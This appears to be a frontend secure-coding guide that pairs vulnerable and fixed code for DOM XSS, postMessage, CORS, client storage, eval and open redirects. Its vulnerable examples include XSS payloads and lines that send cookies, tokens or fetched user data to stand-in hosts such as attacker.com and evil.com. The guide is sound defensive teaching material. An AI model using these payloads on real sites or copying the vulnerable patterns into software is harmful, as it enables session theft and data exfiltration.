<!-- SPDX-License-Identifier: CC-BY-SA-4.0 -->
<!-- SPDX-FileCopyrightText: Lufox Digital GmbH -->

# Frontend Security — Code and Configuration Examples

Worked examples for `frontend-security.md`. Open this when writing or
reviewing a fix; the rules, detection patterns, and checklists live in the
main reference.

## DOM-Based XSS Examples

```javascript
// VULNERABLE: innerHTML with location.hash
// URL: https://example.com/#<img src=x onerror=alert(document.cookie)>
const userContent = decodeURIComponent(location.hash.substring(1));
document.getElementById('output').innerHTML = userContent;

// VULNERABLE: document.write with location.search
const params = new URLSearchParams(location.search);
document.write('<h1>Hello, ' + params.get('name') + '</h1>');

// VULNERABLE: eval with location.hash
eval(location.hash.substring(1));

// VULNERABLE: setTimeout with string argument from user input
// Attacker: ?action=");alert(document.cookie);//
const action = new URLSearchParams(location.search).get('action');
setTimeout('handleAction("' + action + '")', 1000);

// VULNERABLE: jQuery .html() / outerHTML with user input
$('#content').html(location.hash.substring(1));
document.getElementById('widget').outerHTML =
  new URLSearchParams(location.search).get('tpl');
```

```javascript
// SECURE: textContent, DOM APIs, function-reference timers, jQuery .text()
const params = new URLSearchParams(location.search);
const action = params.get('action');
document.getElementById('output').textContent =
  decodeURIComponent(location.hash.substring(1));

const heading = document.createElement('h1');
heading.textContent = 'Hello, ' + params.get('name');
document.body.appendChild(heading);

setTimeout(() => handleAction(action), 1000);
$('#content').text(location.hash.substring(1));

// SECURE: assign a scheme-allowlisted URL through the DOM, not an HTML
// string (it can still contain " in the host — see main reference)
const link = document.createElement('a');
link.href = url.href;
link.textContent = label;
container.appendChild(link);
```

```javascript
// SECURE: DOMPurify when HTML rendering is genuinely required
import DOMPurify from 'dompurify';
document.getElementById('output').innerHTML =
  DOMPurify.sanitize(decodeURIComponent(location.hash.substring(1)));
```

## Subresource Integrity

```bash
# Generate sha384 hash (recommended algorithm); prefix the output with
# "sha384-" for the integrity attribute
openssl dgst -sha384 -binary library.js | openssl base64 -A

# Generate sha256 hash
shasum -a 256 library.js | awk '{print $1}' | xxd -r -p | base64

# Or use the srihash.org web tool; the ssri npm package is a library
# (ssri.fromData(...)), not a CLI
```

```html
<!-- VULNERABLE: no integrity check; a CDN compromise serves malicious code -->
<script src="https://cdn.example.com/jquery-3.7.1.min.js"></script>
<link rel="stylesheet" href="https://cdn.example.com/bootstrap-5.3.0.min.css">

<!-- SECURE: browser verifies the hash before executing/applying -->
<script
  src="https://cdn.example.com/jquery-3.7.1.min.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"
></script>
<link
  rel="stylesheet"
  href="https://cdn.example.com/bootstrap-5.3.0.min.css"
  integrity="sha384-T3c6CoIi6uLrA9TneNEoa7RxnatzjcDSCmG1MXxSR1GAsXEV/Dwwykc2MPK8M2HN"
  crossorigin="anonymous"
>

<!-- Several hashes: only the strongest algorithm present is used, so list
     multiple hashes of the same algorithm for rotation, not weaker ones
     as fallback. Hash values here are placeholders. -->
<script
  src="https://cdn.example.com/lib.js"
  integrity="sha384-abc123... sha384-def456..."
  crossorigin="anonymous"
></script>
```

## postMessage

```javascript
// VULNERABLE: accepts messages from any origin, feeds them to innerHTML
window.addEventListener('message', function (event) {
  document.getElementById('output').innerHTML = event.data;
});

// VULNERABLE: wildcard targetOrigin — if the child iframe navigates away,
// the secret is delivered to whatever origin replaces it
document.getElementById('child').contentWindow
  .postMessage({ token: 'secret-session-token' }, '*');
```

```html
<!-- Attacker's page -->
<iframe id="target" src="https://victim.com/page"></iframe>
<script>
  document.getElementById('target').contentWindow
    .postMessage('<img src=x onerror=alert(document.cookie)>', '*');
</script>
```

```javascript
// SECURE: origin allowlist, shape validation, safe sink
window.addEventListener('message', function (event) {
  const allowedOrigins = [
    'https://trusted-partner.com',
    'https://app.example.com'
  ];
  if (!allowedOrigins.includes(event.origin)) {
    console.warn('Rejected message from untrusted origin:', event.origin);
    return;
  }
  if (typeof event.data !== 'string') {
    console.warn('Rejected non-string message');
    return;
  }
  document.getElementById('output').textContent = event.data;
});

// SECURE: explicit targetOrigin when sending
document.getElementById('child').contentWindow.postMessage(
  { action: 'updateSettings', theme: 'dark' },
  'https://trusted-child.example.com'
);
```


## Client-Side Storage

```javascript
// VULNERABLE: tokens/PII in web storage — any XSS reads them, e.g.
// new Image().src = 'https://attacker.com/steal?t=' + localStorage.getItem('auth_token');
localStorage.setItem('auth_token', response.jwt);
localStorage.setItem('refresh_token', response.refreshToken);
sessionStorage.setItem('user_email', user.email);
sessionStorage.setItem('user_ssn', user.ssn);
sessionStorage.setItem('credit_card', user.cardNumber);
```

```javascript
// SECURE: httpOnly cookie set by the server, invisible to JavaScript
// Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict; Path=/
fetch('/api/data', { method: 'GET', credentials: 'include' });

// SECURE: non-sensitive preferences only
localStorage.setItem('theme', 'dark');
localStorage.setItem('language', 'en');
localStorage.setItem('sidebar_collapsed', 'true');

// SECURE: sensitive state server-side behind the session cookie,
// instead of localStorage cart_total/discount_code the client can edit
fetch('/api/cart', { method: 'GET', credentials: 'include' })
  .then(r => r.json()).then(cart => renderCart(cart));
```

## CORS Configurations

```php
<?php
// VULNERABLE: reflects any origin, with credentials
header('Access-Control-Allow-Origin: ' . $_SERVER['HTTP_ORIGIN']);
header('Access-Control-Allow-Credentials: true');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
```

```nginx
# VULNERABLE: Nginx reflecting origin without validation
location /api/ {
    if ($http_origin) {
        add_header 'Access-Control-Allow-Origin' $http_origin;
        add_header 'Access-Control-Allow-Credentials' 'true';
    }
}
```

```apache
# VULNERABLE: Apache allowing all origins with credentials
<IfModule mod_headers.c>
    SetEnvIf Origin ".*" ORIGIN=$0
    Header set Access-Control-Allow-Origin "%{ORIGIN}e"
    Header set Access-Control-Allow-Credentials "true"
</IfModule>
```

```php
<?php
// SECURE: strict origin allowlist
$allowedOrigins = ['https://app.example.com', 'https://admin.example.com'];
$origin = $_SERVER['HTTP_ORIGIN'] ?? '';
$allowed = in_array($origin, $allowedOrigins, true);

header('Vary: Origin'); // always: the response varies by Origin either way

if ($allowed) {
    header('Access-Control-Allow-Origin: ' . $origin);
    header('Access-Control-Allow-Credentials: true');
    header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
    header('Access-Control-Allow-Headers: Content-Type, Authorization');
    header('Access-Control-Max-Age: 86400');
}

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    // Unknown origins get no CORS headers, so the browser blocks them;
    // answer their preflight with an error rather than a bare 204.
    http_response_code($allowed ? 204 : 403);
    exit;
}
```

```nginx
# SECURE: Nginx origin allowlist using map
map $http_origin $cors_origin {
    default "";
    "https://app.example.com" $http_origin;
    "https://admin.example.com" $http_origin;
}

location /api/ {
    # An empty $cors_origin omits the Allow-Origin header, so unknown
    # origins get no CORS grant. Headers sit at location level, not in
    # if blocks, whose add_header set would replace these on preflight.
    add_header 'Access-Control-Allow-Origin' $cors_origin always;
    add_header 'Access-Control-Allow-Credentials' 'true' always;
    add_header 'Access-Control-Allow-Methods' 'GET, POST, OPTIONS' always;
    add_header 'Access-Control-Allow-Headers' 'Content-Type, Authorization' always;
    add_header 'Access-Control-Max-Age' 86400 always;
    add_header 'Vary' 'Origin' always;

    if ($request_method = 'OPTIONS') {
        return 204;
    }
}
```

```apache
# SECURE: Apache origin allowlist
<IfModule mod_headers.c>
    SetEnvIf Origin "^https://(app|admin)\.example\.com$" ORIGIN=$0
    Header set Access-Control-Allow-Origin "%{ORIGIN}e" env=ORIGIN
    Header set Access-Control-Allow-Credentials "true" env=ORIGIN
    Header set Access-Control-Allow-Methods "GET, POST, OPTIONS" env=ORIGIN
    Header set Vary "Origin"
</IfModule>
```

Null-origin exploitation (a server that whitelists `null`):

```html
<!-- Attacker page: sandboxed iframe sends Origin: null -->
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://victim.com/api/user', { credentials: 'include' })
      .then(r => r.json())
      .then(data => {
        new Image().src = 'https://attacker.com/steal?d=' + JSON.stringify(data);
      });
  </script>
"></iframe>
```

## JavaScript Dependency Auditing

```bash
npm audit
npm audit --omit=dev      # production dependencies only (--production is the deprecated alias)
npm audit fix             # auto-fix where possible
npm audit fix --force     # major version bumps — review changes

yarn audit                # yarn v1
yarn audit --level critical
yarn npm audit            # yarn v2+/berry
pnpm audit
pnpm audit --prod
```

| Tool | Capability |
|------|-----------|
| `npm audit` / `yarn audit` | Known vulnerability database (GitHub Advisory DB) |
| Snyk | Vulnerability scanning + fix PRs + license compliance |
| Socket.dev | Supply chain attacks: typosquatting, install scripts, obfuscated code, network access |
| Renovate / Dependabot | Automated dependency update PRs |
| `npm-audit-resolver` | Track audit exceptions and resolutions |

```bash
# Lock-file-strict installs in CI (fail if lock file is out of sync)
npm ci
yarn install --frozen-lockfile   # yarn v1
yarn install --immutable         # yarn v2+
```

```yaml
# GitHub Actions: dependency audit step
name: Security Audit
on: [push, pull_request]
jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: '20'
      - run: npm ci
      - run: npm audit --audit-level=high
      - name: Socket.dev analysis
        uses: SocketDev/socket-security-action@v1
```

```yaml
# GitLab CI: dependency scanning
dependency_audit:
  stage: test
  image: node:20
  script:
    - npm ci
    - npm audit --audit-level=high
  allow_failure: false
```

## Dynamic Code Execution

```javascript
// VULNERABLE: eval / Function / template construction from user input
const expr = new URLSearchParams(location.search).get('calc');
document.getElementById('result').textContent = eval(expr);
// Attacker: ?calc=fetch('https://evil.com/steal?c='+document.cookie)

const fn = new Function('a', 'b', 'return a ' + getUserInput() + ' b');
// Attacker input: "+ 0; fetch('https://evil.com/steal?c='+document.cookie); //"

const greeting = eval('`Hello, ${name}!`');
// Attacker name: ${constructor.constructor('return this')().fetch('https://evil.com')}

const render = new Function('data', 'return `' + getUserInput() + '`');
// Attacker: ${constructor.constructor("alert(1)")()}
```

```javascript
// SECURE: restricted expression parser instead of eval. mathjs is not a
// sandbox by itself: disable the functions its security docs list, and
// keep the evaluate reference taken before disabling it.
import { create, all } from 'mathjs';
const math = create(all);
const limitedEvaluate = math.evaluate;
const disabled = () => { throw new Error('disabled'); };
math.import({
  import: disabled, createUnit: disabled, reviver: disabled,
  evaluate: disabled, parse: disabled, simplify: disabled,
  derivative: disabled, resolve: disabled,
}, { override: true });

try {
  document.getElementById('result').textContent =
    String(limitedEvaluate(new URLSearchParams(location.search).get('calc')));
} catch (e) {
  document.getElementById('result').textContent = 'Invalid expression';
}

// SECURE: allowlist of operations instead of dynamic code
const OPERATIONS = {
  add: (a, b) => a + b,
  subtract: (a, b) => a - b,
  multiply: (a, b) => a * b,
  divide: (a, b) => (b !== 0 ? a / b : NaN),
};
const operation = getUserInput();
// Object.hasOwn, not `in`: 'constructor' in OPERATIONS is true via the
// prototype chain and would pass the allowlist check.
if (Object.hasOwn(OPERATIONS, operation)) {
  console.log(OPERATIONS[operation](2, 3));
}

// SECURE: function references, never strings, to timers
setTimeout(() => handleAction(sanitizedInput), 1000);
setInterval(() => pollServer(), 5000);
```

## Open Redirects

```javascript
// VULNERABLE (each line an alternative): navigation target straight from
// a URL parameter. Attacker: ?redirect=https://evil.com/phishing
// or ?redirect=javascript:alert(document.cookie)
window.location.href = new URLSearchParams(location.search).get('redirect');
window.location.assign(new URLSearchParams(location.search).get('next'));
window.location.replace(new URLSearchParams(location.search).get('return'));
```

```html
<!-- VULNERABLE: server renders user input into meta refresh -->
<meta http-equiv="refresh" content="0;url=USER_INPUT_HERE">
```

```javascript
// SECURE: parse, require http(s), validate origin against an allowlist
function safeRedirect(userUrl, allowedOrigins) {
  const fallback = '/';
  try {
    const parsed = new URL(userUrl, window.location.origin);
    if (!['http:', 'https:'].includes(parsed.protocol)) return fallback;
    if (!allowedOrigins.includes(parsed.origin)) return fallback;
    return parsed.href;
  } catch (e) {
    return fallback;
  }
}

window.location.href = safeRedirect(
  new URLSearchParams(location.search).get('redirect'),
  ['https://app.example.com', 'https://accounts.example.com']
);

// SECURE: same-origin only. Return the parsed href, never a path string:
// '/.//evil.com' has the path '//evil.com', which the browser re-parses
// as protocol-relative. The scheme check matters because a blob: URL of
// the page's own origin passes an origin-only check.
function safeRelativeRedirect(userPath) {
  const fallback = '/';
  try {
    const parsed = new URL(userPath, window.location.origin);
    if (parsed.origin !== window.location.origin) return fallback;
    if (!['http:', 'https:'].includes(parsed.protocol)) return fallback;
    return parsed.href;
  } catch (e) {
    return fallback;
  }
}
```

## Password Forms

```html
<!-- VULNERABLE: no method, so a native submit is a GET with passwords in the URL -->
<form id="change-password">
  <input name="username" autocomplete="username">
  <input type="password" name="current_password">
  <input type="password" name="new_password">
  <button type="submit">Change password</button>
</form>
<script type="module" src="/js/app.js"></script> <!-- preventDefault() + POSTs JSON -->

<!-- SECURE: POST, and unusable until the handler exists -->
<form id="change-password" method="post">
  <noscript><p>This form requires JavaScript.</p></noscript>
  <input name="username" autocomplete="username">
  <input type="password" name="current_password">
  <input type="password" name="new_password">
  <!-- autocomplete="off": Firefox otherwise restores the enabled state on reload -->
  <button type="submit" disabled autocomplete="off">Change password</button>
</form>
<script type="module" src="/js/app.v2.js"></script> <!-- versioned URL -->
```

```javascript
// Register the handler first, then enable the button.
const form = document.getElementById('change-password');
form.addEventListener('submit', (event) => {
  event.preventDefault();
  // ... fetch('/api/...', { method: 'POST', body: JSON.stringify(...) })
});
form.querySelector('button[type="submit"]').disabled = false;
```
